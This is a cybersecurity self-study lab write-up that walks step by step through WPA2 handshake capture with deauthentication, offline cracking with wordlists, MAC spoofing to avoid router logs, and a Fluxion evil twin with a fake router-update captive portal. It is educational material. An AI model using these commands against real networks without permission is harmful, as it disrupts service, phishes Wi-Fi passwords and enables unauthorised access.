# Evil Twin & WPA2 Handshake Capture Lab
> **Scope:** Personal home routers only, both owned by family members with knowledge of the lab. Conducted for educational purposes as part of a cybersecurity self-study portfolio.

---

## Lab Environment

| Item | Detail |
|---|---|
| OS | Kali Linux (USB persistence, 64GB SanDisk) |
| Built-in adapter | Intel 8265 — managed mode only (cannot do AP + monitor simultaneously) |
| External adapter | RTL8812AU — monitor mode + packet injection capable |
| Target | Personal home WPA2 router |
| Boot method | BIOS boot menu → USB → Kali persistent |

---

## Phase 1 — WPA2 Handshake Capture

### Concept
The WPA2 4-way handshake occurs when a device connects to a router. Capturing this handshake allows offline password cracking — the attacker never needs to interact with the router directly after capture.

Two capture methods exist:
- **Passive:** Wait for a device to connect naturally during scan
- **Active (deauth):** Force devices to disconnect and reconnect, triggering the handshake immediately

### Step 1 — Identify Adapters
```bash
iwconfig
sudo airmon-ng
```
Identify which interface is the external RTL8812AU adapter (typically `wlan1`).

### Step 2 — Kill Interfering Processes
```bash
sudo airmon-ng check kill
```
> This kills NetworkManager and drops internet on the laptop. Expected behavior.

### Step 3 — Enable Monitor Mode
```bash
sudo airmon-ng start wlan1
iwconfig   # verify Mode:Monitor
```

### Step 4 — MAC Address Spoofing (Recommended)
```bash
sudo ip link set wlan1 down
sudo macchanger -r wlan1
sudo ip link set wlan1 up
macchanger -s wlan1   # verify new MAC applied
```
Good practice before any wireless assessment — prevents adapter MAC from appearing in router logs.

### Step 5 — Scan for Target
```bash
sudo airodump-ng wlan1
```
Record:
- `BSSID` — router MAC address
- `CH` — channel number
- `ESSID` — network name

> **Observation:** Passive handshake capture is sometimes possible here — if a device reconnects during the scan, the handshake appears in the top-right corner without any deauth needed.

### Step 6 — Focused Capture on Target
```bash
sudo airodump-ng --bssid [TARGET_BSSID] -c [CHANNEL] -w capture_output wlan1
```
Leave running in Terminal 1.

### Step 7 — Deauth Attack to Trigger Handshake
```bash
sudo aireplay-ng --deauth 10 -a [TARGET_BSSID] wlan1
```
Kicks connected devices offline. When they reconnect automatically, handshake is captured.

### Step 8 — Confirm Handshake
Terminal 1 shows:
```
WPA handshake: [TARGET_BSSID]
```
Capture file saved as `capture_output-01.cap`.

### Step 9 — Restore Network
```bash
sudo airmon-ng stop wlan1
sudo systemctl restart NetworkManager
sudo systemctl restart wpa_supplicant
```

### Step 10 — Verify Capture File
```bash
aircrack-ng capture_output-01.cap
```
Confirms the handshake is valid and ready for cracking.

---

## Phase 2 — Offline Password Cracking

### Why Offline Cracking Works
WPA2 does not transmit the password — it transmits a hash derived from the password. Cracking means guessing the password, hashing it the same way, and comparing against the captured hash. No live interaction with the router required after capture.

### Method 1 — RockYou Wordlist
```bash
aircrack-ng capture_output-01.cap -w /usr/share/wordlists/rockyou.txt
```

| Scenario | Time | Result |
|---|---|---|
| Weak/common password | Seconds to minutes | `KEY FOUND!` |
| Not in wordlist | 30–60 min | `Passphrase not in dictionary` |

### Method 2 — Custom Targeted Wordlist
Created a wordlist using locally relevant words — names, Georgian words, common local patterns.

```bash
aircrack-ng capture_output-01.cap -w custom_wordlist.txt
```

**Key insight:** RockYou is an English-language wordlist built from leaked databases. Passwords in other languages or local naming patterns often aren't in it. A targeted custom wordlist is more effective for regional targets.

### Method 3 — Pattern-Based Generation with Crunch
```bash
crunch [min_length] [max_length] -t [pattern] -o generated_list.txt
aircrack-ng capture_output-01.cap -w generated_list.txt
```

Useful when you know the password follows a specific pattern (e.g., a name followed by numbers).

---

## Phase 3 — Evil Twin with Captive Portal (Fluxion)

### Why a Standard Fake AP Doesn't Capture WPA2 Passwords

A common misconception: setting up a fake open AP and running a packet capture will reveal the WPA2 password. **This is wrong.** WPA2 encrypts the password in the 4-way handshake — it is never transmitted in plaintext, not even to the legitimate router.

**Fluxion's approach:** Instead of trying to capture an encrypted credential, it creates a fake AP with a **captive portal** — a fake browser page that looks like the router's admin interface. The victim types the password in plain text into a web form. Fluxion then verifies the submitted password against the previously captured handshake before displaying it.

### Prerequisites
- Valid handshake capture file from Phase 1
- Fluxion installed
- RTL8812AU adapter (Intel built-in cannot run AP mode and monitor simultaneously)

### Attack Flow

```
1. Fluxion deauths the real router → all devices disconnect
2. Fake open AP created with identical SSID
3. Victim connects to fake AP (no password required — open network)
4. All HTTP traffic redirected to captive portal
5. Fake "Router Security Update" page displayed in browser
6. Victim enters WiFi password into the form
7. Fluxion verifies entered password against captured handshake
8. On match: password confirmed and displayed to attacker
```

### Why This Works (Social Engineering, Not Cryptography)
This attack bypasses WPA2 encryption entirely. It doesn't break the crypto — it tricks the human. The victim sees a familiar-looking page asking for their WiFi password and assumes it's a legitimate router notification.

### Adapter Requirement
The RTL8812AU is required because:
- It supports both monitor mode and AP mode simultaneously via virtual interfaces
- The Intel 8265 (built-in) cannot do this — it can only be in one mode at a time

### Fluxion Launch
```bash
cd ~/fluxion
sudo ./fluxion.sh
```

**Configuration sequence used:**
- Attack type: Captive Portal
- External adapter for AP (RTL8812AU)
- Deauth method: aireplay-ng (more reliable than mdk4)
- AP service: hostapd
- Handshake verification: cowpatty
- Captive portal: disconnected (forces redirect)
- SSL: none

---

## Cleanup

Always run after completing the lab:
```bash
sudo airmon-ng stop wlan1
sudo systemctl restart NetworkManager
sudo systemctl restart wpa_supplicant
```

Full cleanup if processes are stuck:
```bash
sudo killall airbase-ng aireplay-ng hostapd dnsmasq wpa_supplicant 2>/dev/null
sudo airmon-ng stop wlan0mon 2>/dev/null
sudo iw dev wlan0mon del 2>/dev/null
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up
sudo systemctl restart NetworkManager
sudo systemctl restart wpa_supplicant
```

---

## Key Technical Takeaways

| Finding | Explanation |
|---|---|
| Passive capture is possible | Handshake can be captured without deauth if a device reconnects during scan |
| Deauth speeds it up | Forces immediate reconnection rather than waiting |
| tcpdump on fake AP won't work | WPA2 password is never in plaintext on the wire |
| Fluxion bypasses crypto via social engineering | Tricks the user into typing the password — doesn't break encryption |
| RTL8812AU is required | Intel 8265 cannot run AP + monitor simultaneously |
| MAC spoofing before any action | Prevents adapter identification in router association logs |
| Custom wordlists outperform RockYou for regional targets | Language and culture-specific patterns not in generic dictionaries |

---

## Honest Limitations

- Attack requires the victim to connect to the fake AP and enter their password — not guaranteed
- Captive portal effectiveness depends on how convincing the fake page looks
- A victim on a managed device with certificate pinning or a VPN may not see the portal
- This attack is purely social engineering at the final stage — the crypto is not broken
- Deauth attacks are detectable by wireless IDS (e.g., Kismet, enterprise APs with WIDS)

---

## Hardware Used

| Hardware | Role |
|---|---|
| RTL8812AU (external USB adapter) | Monitor mode, packet injection, AP mode |
| Intel 8265 (built-in) | Managed mode only — not used for attacks |
| 64GB SanDisk USB | Kali Linux persistent installation |

## Software Used

| Tool | Purpose |
|---|---|
| `airmon-ng` | Enable/disable monitor mode |
| `airodump-ng` | Packet capture and network scanning |
| `aireplay-ng` | Deauthentication attack |
| `aircrack-ng` | Offline WPA2 handshake cracking |
| `macchanger` | MAC address spoofing |
| `crunch` | Custom wordlist generation |
| `fluxion` | Automated Evil Twin + captive portal framework |
| `hostapd` | Software AP for fake network |
| `cowpatty` | Handshake verification |

---

*Conducted on personally owned devices and routers for educational and portfolio purposes. CE undergraduate cybersecurity self-study lab.*
